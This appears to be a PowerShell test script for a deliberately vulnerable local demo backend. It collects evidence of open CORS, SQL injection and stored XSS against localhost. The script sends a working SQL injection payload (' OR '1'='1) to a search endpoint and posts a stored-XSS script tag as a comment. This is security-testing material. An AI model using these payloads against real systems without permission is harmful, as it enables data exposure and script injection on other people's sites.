# run-tests.ps1
# Usage: from backend folder where server runs:
#  powershell -ExecutionPolicy Bypass -File .\run-tests.ps1
# (or open PowerShell and run .\run-tests.ps1)

Set-StrictMode -Version Latest
$ErrorActionPreference = 'Stop'

# Configuration
$base = "http://localhost:4000"
$prodId = 1
$reportsDir = Join-Path -Path (Get-Location) -ChildPath "scan-reports"

# Ensure output folder exists
if (-not (Test-Path $reportsDir)) {
  New-Item -ItemType Directory -Path $reportsDir | Out-Null
}

Write-Host "Saving scan outputs to: $reportsDir" -ForegroundColor Cyan

# Helper to save JSON prettily
function Save-Json($obj, $path) {
  $json = $obj | ConvertTo-Json -Depth 10
  $json | Out-File -FilePath $path -Encoding UTF8
}

# 1) Baseline products (control)
try {
  Write-Host "`n[1/6] Fetching baseline product list..." -ForegroundColor Green
  $products = Invoke-RestMethod -Uri "$base/api/products" -Method Get -ErrorAction Stop
  Save-Json $products (Join-Path $reportsDir "products-baseline.json")
  Write-Host "  -> saved products-baseline.json (count: $($products.Count))"
} catch {
  Write-Host "  ERROR fetching products: $_" -ForegroundColor Red
}

# 2) Show headers (to capture open CORS)
try {
  Write-Host "`n[2/6] Fetching response headers (raw)..." -ForegroundColor Green
  $resp = Invoke-WebRequest -Uri "$base/api/products" -Method Get -ErrorAction Stop
  $hdrText = ""
  $hdrText += "Status: $($resp.StatusCode) $($resp.StatusDescription)`n`n"
  $hdrText += "Headers:`n"
  foreach ($k in $resp.Headers.Keys) {
    $hdrText += "$k: $($resp.Headers[$k])`n"
  }
  $hdrText | Out-File -FilePath (Join-Path $reportsDir "products-headers.txt") -Encoding UTF8
  Write-Host "  -> saved products-headers.txt"
} catch {
  Write-Host "  ERROR fetching headers: $_" -ForegroundColor Red
}

# 3) Normal search (expected no results)
try {
  Write-Host "`n[3/6] Running normal search (expected empty) ..." -ForegroundColor Green
  $normal = Invoke-RestMethod -Uri "$base/api/products/search?q=__no_such_product__" -Method Get -ErrorAction Stop
  Save-Json $normal (Join-Path $reportsDir "normal-search.json")
  Write-Host "  -> saved normal-search.json (count: $($normal.Count))"
} catch {
  Write-Host "  ERROR normal search: $_" -ForegroundColor Red
}

# 4) SQLi payload search
try {
  Write-Host "`n[4/6] Running SQLi payload search ..." -ForegroundColor Yellow
  $payloadEncoded = "%27%20OR%20%271%27%3D%271"   # encoded: ' OR '1'='1
  $sqli = Invoke-RestMethod -Uri "$base/api/products/search?q=$payloadEncoded" -Method Get -ErrorAction Stop
  Save-Json $sqli (Join-Path $reportsDir "sqli-search.json")
  Write-Host "  -> saved sqli-search.json (count: $($sqli.Count))"
} catch {
  Write-Host "  ERROR SQLi search: $_" -ForegroundColor Red
}

# 5) POST stored XSS payload
try {
  Write-Host "`n[5/6] Posting stored XSS payload to comments..." -ForegroundColor Yellow
  $xssPayload = @{
    username = "attacker"
    text = '<script>console.log("XSS payload executed");alert("XSS: v1")</script>'
  } | ConvertTo-Json

  # Use Invoke-RestMethod for clean JSON POST
  $postResp = Invoke-RestMethod -Uri "$base/api/products/$prodId/comments" -Method Post -Body $xssPayload -ContentType "application/json" -ErrorAction Stop
  $postResp | ConvertTo-Json -Depth 5 | Out-File (Join-Path $reportsDir "xss-post-response.json") -Encoding UTF8
  Write-Host "  -> posted payload; saved xss-post-response.json"
} catch {
  Write-Host "  ERROR posting XSS payload: $_" -ForegroundColor Red
}

# 6) Fetch comments after posting
try {
  Write-Host "`n[6/6] Fetching comments for product $prodId ..." -ForegroundColor Green
  $comments = Invoke-RestMethod -Uri "$base/api/products/$prodId/comments" -Method Get -ErrorAction Stop
  Save-Json $comments (Join-Path $reportsDir "comments-after-xss.json")
  Write-Host "  -> saved comments-after-xss.json (count: $($comments.Count))"
} catch {
  Write-Host "  ERROR fetching comments: $_" -ForegroundColor Red
}

Write-Host "`nDONE. Files written to $reportsDir" -ForegroundColor Cyan
Write-Host "Suggested screenshots to take now:" -ForegroundColor Magenta
Write-Host " - DevTools Network entry for POST (xss-post-network.png)"
Write-Host " - Browser alert when loading product page (xss-alert.png)"
Write-Host " - DevTools Console showing 'XSS payload executed' (xss-console.png)"
Write-Host " - products-headers.txt to show Access-Control-Allow-Origin header (headers-cors.png)"
Write-Host " - normal-search.json vs sqli-search.json difference (search-normal.png / search-sqli.png)"
Write-Host "`nTo revert test data, run: npm run seed in the backend folder."
